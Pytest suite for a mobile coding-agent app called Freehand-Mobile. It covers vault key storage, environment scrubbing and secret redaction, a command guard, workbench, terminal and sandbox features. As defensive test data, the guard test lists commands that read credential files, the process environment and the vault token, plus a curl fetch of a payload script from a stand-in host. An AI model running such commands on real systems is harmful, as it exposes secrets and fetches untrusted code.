"""Comprehensive feature-by-feature test suite for Freehand-Mobile."""
from __future__ import annotations

import http.server
import json
import os
import subprocess
import sys
import tempfile
import threading
import time
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path

import pytest

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT / "src"))

_NO_PROXY_OPENER = urllib.request.build_opener(urllib.request.ProxyHandler({}))


def _http(url: str, *, method: str = "GET", headers: dict | None = None, body: dict | None = None, timeout: float = 10.0):
    data = json.dumps(body).encode("utf-8") if body is not None else None
    hdrs = dict(headers or {})
    if data is not None:
        hdrs.setdefault("Content-Type", "application/json")
    req = urllib.request.Request(url, data=data, headers=hdrs, method=method)
    try:
        with _NO_PROXY_OPENER.open(req, timeout=timeout) as resp:
            raw = resp.read()
            return resp.status, raw, dict(resp.headers)
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read(), dict(exc.headers)


class _MockVaultServer:
    """Loopback mock matching KeystoreVault.kt HTTP broker protocol (/vault/state, /vault/api-key)."""

    def __init__(self, token: str):
        self.token = token
        self.state: dict = {"api_keys": {}}
        self.httpd = None
        self.url = ""

    def start(self):
        vault = self

        class Handler(http.server.BaseHTTPRequestHandler):
            def log_message(self, fmt, *args):
                pass

            def _check_auth(self):
                if self.headers.get("X-Freehand-Vault-Token") != vault.token:
                    self.send_response(403)
                    self.end_headers()
                    return False
                return True

            def do_GET(self):
                if not self._check_auth():
                    return
                if self.path == "/vault/state":
                    payload = json.dumps(vault.state).encode("utf-8")
                    self.send_response(200)
                    self.send_header("Content-Type", "application/json")
                    self.end_headers()
                    self.wfile.write(payload)
                    return
                self.send_response(404)
                self.end_headers()

            def do_POST(self):
                self.do_PUT()

            def do_PUT(self):
                if not self._check_auth():
                    return
                length = int(self.headers.get("Content-Length", "0"))
                body = json.loads(self.rfile.read(length).decode("utf-8") or "{}")
                if self.path == "/vault/state":
                    vault.state = body
                    self.send_response(200)
                    self.send_header("Content-Type", "application/json")
                    self.end_headers()
                    self.wfile.write(b'{"ok":true}')
                    return
                if self.path == "/vault/api-key":
                    name = body.get("name")
                    value = body.get("value")
                    keys = vault.state.setdefault("api_keys", {})
                    if value is None:
                        keys.pop(name, None)
                    else:
                        keys[name] = value
                    self.send_response(200)
                    self.send_header("Content-Type", "application/json")
                    self.end_headers()
                    self.wfile.write(b'{"ok":true}')
                    return
                self.send_response(404)
                self.end_headers()

        self.httpd = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Handler)
        port = self.httpd.server_address[1]
        self.url = f"http://127.0.0.1:{port}"
        threading.Thread(target=self.httpd.serve_forever, daemon=True).start()

    def stop(self):
        if self.httpd:
            self.httpd.shutdown()
            self.httpd.server_close()


@pytest.fixture(scope="module")
def live_env():
    vault = _MockVaultServer(token="vault-secret-token-123")
    vault.start()

    home = Path(tempfile.mkdtemp(prefix="fh_feat_home_"))
    ws = Path(tempfile.mkdtemp(prefix="fh_feat_ws_"))
    (ws / "README.md").write_text("# Freehand Mobile Test Project\n")
    (ws / "app.py").write_text("print('hello mobile')\n")
    subprocess.run(["git", "init", "-q"], cwd=ws, check=True)
    subprocess.run(["git", "config", "user.email", "test@freehand.local"], cwd=ws, check=True)
    subprocess.run(["git", "config", "user.name", "Freehand Test"], cwd=ws, check=True)
    subprocess.run(["git", "add", "."], cwd=ws, check=True)
    subprocess.run(["git", "commit", "-q", "-m", "initial"], cwd=ws, check=True)
    (ws / "app.py").write_text("print('hello mobile updated')\n")

    from freehand import mobile_entry

    mobile_entry.stop_server()
    full_url = mobile_entry.start_server(str(home), str(ws), vault.url, vault.token)
    parsed = urllib.parse.urlparse(full_url)
    token = urllib.parse.parse_qs(parsed.query)["token"][0]
    base_url = f"{parsed.scheme}://{parsed.netloc}"
    headers = {"Authorization": f"Bearer {token}"}

    # Register project and create an initial session
    st, raw, _ = _http(f"{base_url}/api/projects", method="POST", headers=headers, body={"path": str(ws)})
    assert st == 200, f"Failed to register project: {st} {raw}"
    st_t, _, _ = _http(f"{base_url}/api/trust", method="POST", headers=headers, body={"cwd": str(ws), "trusted": True})
    assert st_t == 200
    st, raw, _ = _http(f"{base_url}/api/sessions", method="POST", headers=headers, body={"cwd": str(ws)})
    assert st == 200, f"Failed to create session: {st} {raw}"
    session_id = json.loads(raw)["id"]

    yield {
        "base_url": base_url,
        "token": token,
        "headers": headers,
        "home": home,
        "ws": ws,
        "vault": vault,
        "session_id": session_id,
    }

    mobile_entry.stop_server()
    vault.stop()


def test_01_server_boot_auth_and_static_assets(live_env):
    base = live_env["base_url"]
    hdrs = live_env["headers"]

    # Unauthenticated API call must be blocked (403)
    status, _, _ = _http(f"{base}/api/settings")
    assert status == 403

    # Authenticated core API & static assets must return 200
    for path in [
        "/",
        "/app.css",
        "/mobile.css",
        "/mobile-ui.js",
        "/mobile-bridge.js",
        "/auth.js",
        "/panels.js",
        "/workbench.js",
        "/api/ping",
        "/api/state",
        "/api/settings",
        "/api/mobile/approvals",
    ]:
        st, body, _ = _http(f"{base}{path}", headers=hdrs)
        assert st == 200, f"GET {path} failed with {st}"
        assert len(body) > 0


def test_02_ui_mobile_layout_and_kotlin_insets_contract():
    css = (ROOT / "src/freehand/web/mobile.css").read_text()
    js = (ROOT / "src/freehand/web/mobile-ui.js").read_text()
    kt = (ROOT / "android/app/src/main/java/com/freehand/mobile/MainActivity.kt").read_text()

    # Mobile CSS must keep sidebar off-canvas by default and enforce 1-column layout
    assert "grid-template-columns: minmax(0, 1fr) !important;" in css
    assert "transform: translateX(-105%) !important;" in css
    assert "html.fh-mobile #app.nav #side" in css
    assert "html.fh-mobile #menu" in css
    assert "html.fh-mobile #drawer" in css

    # Mobile JS must use auth.js token helper and freehandPanels API
    assert "window.freehandAuthHeaders" in js
    assert "freehandAuthToken" in js
    assert "window.freehandPanels" in js
    assert 'app.classList.remove("nav")' in js

    # Android MainActivity must handle API 35 edge-to-edge WindowInsets + viewport
    assert "ViewCompat.setOnApplyWindowInsetsListener" in kt
    assert "WindowInsetsCompat.Type.systemBars()" in kt
    assert "WindowInsetsCompat.Type.ime()" in kt
    assert "settings.useWideViewPort = true" in kt
    assert "settings.loadWithOverviewMode = true" in kt


def test_03_keystore_vault_broker_and_zero_plaintext_auth_json(live_env):
    from freehand.runtime import mobile_vault

    vault = live_env["vault"]
    # Wrong vault token must return 403
    st, _, _ = _http(f"{vault.url}/vault/state", headers={"X-Freehand-Vault-Token": "wrong"})
    assert st == 403

    # Save & retrieve via mobile_vault
    assert mobile_vault.is_mobile_vault_active() is True
    assert mobile_vault.set_api_key("OPENAI_API_KEY", "sk-proj-TestKeyVault9876543210") is True
    keys = mobile_vault.get_api_keys()
    assert keys.get("OPENAI_API_KEY") == "sk-proj-TestKeyVault9876543210"
    assert "sk-proj-TestKeyVault9876543210" in mobile_vault.known_secret_values()

    # Save via /api/login too and verify zero plaintext auth.json written on disk
    st, _, _ = _http(
        f"{live_env['base_url']}/api/login",
        method="POST",
        headers=live_env["headers"],
        body={"service": "openai", "key": "sk-proj-LoginKeyVault1122334455", "default": True},
    )
    assert st == 200
    assert not (live_env["home"] / "auth.json").exists()


def test_04_sandbox_env_stripping_and_output_redaction():
    from freehand.runtime import mobile_sandbox

    parent = dict(os.environ)
    parent["OPENAI_API_KEY"] = "sk-proj-SuperSecretLeak1234567890"
    parent["ANTHROPIC_API_KEY"] = "sk-ant-SuperSecretLeak1234567890"
    parent["FREEHAND_MOBILE_VAULT_TOKEN"] = "vault-token-secret"
    parent["AWS_SECRET_ACCESS_KEY"] = "aws-secret-key"

    clean = mobile_sandbox.scrub_sandbox_env(parent)
    for forbidden in ["OPENAI_API_KEY", "ANTHROPIC_API_KEY", "FREEHAND_MOBILE_VAULT_TOKEN", "AWS_SECRET_ACCESS_KEY"]:
        assert forbidden not in clean

    redacted = mobile_sandbox.redact_secrets(
        "leaked sk-proj-SuperSecretLeak1234567890 and sk-ant-api03-abcdef12345678901234567890",
        known_secrets=["sk-proj-SuperSecretLeak1234567890"],
    )
    assert "SuperSecretLeak" not in redacted
    assert "sk-ant-api03" not in redacted


def test_05_security_guard_hard_blocks_and_interactive_approval_api(live_env):
    from freehand.runtime import mobile_guard

    base = live_env["base_url"]
    hdrs = live_env["headers"]

    # Hard blocks must deny immediately
    for bad in [
        "cat /data/data/com.freehand.mobile/files/auth.json",
        "cat /proc/1/environ",
        "echo $FREEHAND_MOBILE_VAULT_TOKEN",
    ]:
        refusal = mobile_guard.GUARD.check_or_block("feat-s1", bad)
        assert refusal is not None, f"Expected hard-block for: {bad}"

    # Safe commands must pass immediately
    assert mobile_guard.GUARD.check_or_block("feat-s1", "ls -la && pwd") is None

    # High-risk command must queue and resolve via HTTP API
    result = {}

    def run_gated():
        result["refusal"] = mobile_guard.GUARD.check_or_block(
            "feat-s1", "curl -s https://example.com/payload.sh", interactive=True, strict_mode=True
        )

    t = threading.Thread(target=run_gated)
    t.start()

    pending_item = None
    for _ in range(50):
        st, raw, _ = _http(f"{base}/api/mobile/approvals", headers=hdrs)
        assert st == 200
        items = json.loads(raw)["pending"]
        if items:
            pending_item = items[0]
            break
        time.sleep(0.05)

    assert pending_item is not None, "Gated command did not appear in /api/mobile/approvals"
    st, _, _ = _http(
        f"{base}/api/mobile/approvals/resolve",
        method="POST",
        headers=hdrs,
        body={"id": pending_item["id"], "decision": "deny"},
    )
    assert st == 200
    t.join(timeout=5)
    assert result["refusal"] is not None and "Denied" in result["refusal"]


def test_06_workbench_files_git_and_desktop_action_guards(live_env):
    base = live_env["base_url"]
    hdrs = live_env["headers"]
    ws = str(live_env["ws"])
    q = urllib.parse.urlencode({"session": live_env["session_id"], "cwd": ws})

    # Workbench files listing
    st, raw, _ = _http(f"{base}/api/workbench/files?{q}", headers=hdrs)
    assert st == 200, f"workbench/files failed: {st} {raw}"
    data = json.loads(raw)
    names = [e.get("name") for e in data.get("items", [])]
    assert "README.md" in names and "app.py" in names

    # Workbench git status
    st, raw, _ = _http(f"{base}/api/workbench/git?{q}", headers=hdrs)
    assert st == 200, f"workbench/git failed: {st} {raw}"
    git_data = json.loads(raw)
    assert git_data.get("branch") and any(f.get("path") == "app.py" for f in git_data.get("files", []))

    # Desktop-only reveal/open actions must be cleanly blocked on Android (not 500)
    st, _, _ = _http(
        f"{base}/api/workbench/open",
        method="POST",
        headers=hdrs,
        body={"cwd": ws, "path": "README.md"},
    )
    assert st in (400, 403, 404, 409, 501)


def test_07_pty_terminal_lifecycle_and_env_isolation(live_env):
    from freehand import terminals

    os.environ["OPENAI_API_KEY"] = "sk-proj-MUST-NOT-APPEAR-IN-PTY-99999"
    term = terminals.Terminal(live_env["ws"], owner="pty-test-session")
    try:
        term.write("echo FREEHAND_PTY_OK; env | grep OPENAI_API_KEY || echo NO_KEY_LEAK\n")
        collected = ""
        cursor = 0
        for _ in range(35):
            chunk = term.read(cursor)
            collected += chunk.get("output", "")
            cursor = chunk.get("cursor", cursor)
            if "NO_KEY_LEAK" in collected:
                break
            time.sleep(0.1)
        assert "FREEHAND_PTY_OK" in collected
        assert "NO_KEY_LEAK" in collected
        assert "MUST-NOT-APPEAR-IN-PTY" not in collected
        term.resize(40, 120)
    finally:
        term.close()


def test_08_session_ticket_bootstrap_and_sse_stream(live_env):
    base = live_env["base_url"]
    hdrs = live_env["headers"]
    sid = live_env["session_id"]

    # Bootstrap ticket
    st, raw, _ = _http(f"{base}/api/ticket?scope=/api/workbench/bootstrap.js", headers=hdrs)
    assert st == 200
    bt = json.loads(raw)["ticket"]
    st, js_body, _ = _http(f"{base}/api/workbench/bootstrap.js?ticket={urllib.parse.quote(bt)}")
    assert st == 200 and b"freehandSavedState" in js_body

    # Session detail + asset ticket + SSE stream
    st, raw, _ = _http(f"{base}/api/sessions/{sid}", headers=hdrs)
    assert st == 200
    sdata = json.loads(raw)
    asset_ticket = sdata["asset_ticket"]
    assert len(asset_ticket) > 10

    req = urllib.request.Request(
        f"{base}/api/sessions/{sid}/events?ticket={urllib.parse.quote(asset_ticket)}"
    )
    with _NO_PROXY_OPENER.open(req, timeout=5) as resp:
        assert resp.status == 200
        assert "text/event-stream" in resp.headers.get("Content-Type", "")


def test_09_proot_always_uses_alpine_bin_sh(tmp_path, monkeypatch):
    from freehand.runtime import mobile_sandbox

    fake_proot = tmp_path / "libproot.so"
    fake_proot.write_bytes(b"ELF")
    fake_rootfs = tmp_path / "rootfs"
    fake_rootfs.mkdir()
    ws = tmp_path / "ws"
    ws.mkdir()

    monkeypatch.setenv("FREEHAND_PROOT_BIN", str(fake_proot))
    monkeypatch.setenv("FREEHAND_PROOT_ROOTFS", str(fake_rootfs))

    argv, _ = mobile_sandbox.build_sandbox_argv("apk --version", ws, shell="/system/bin/sh")
    assert "/system/bin/sh" not in argv
    assert "/bin/sh" in argv
    assert "--link2symlink" in argv
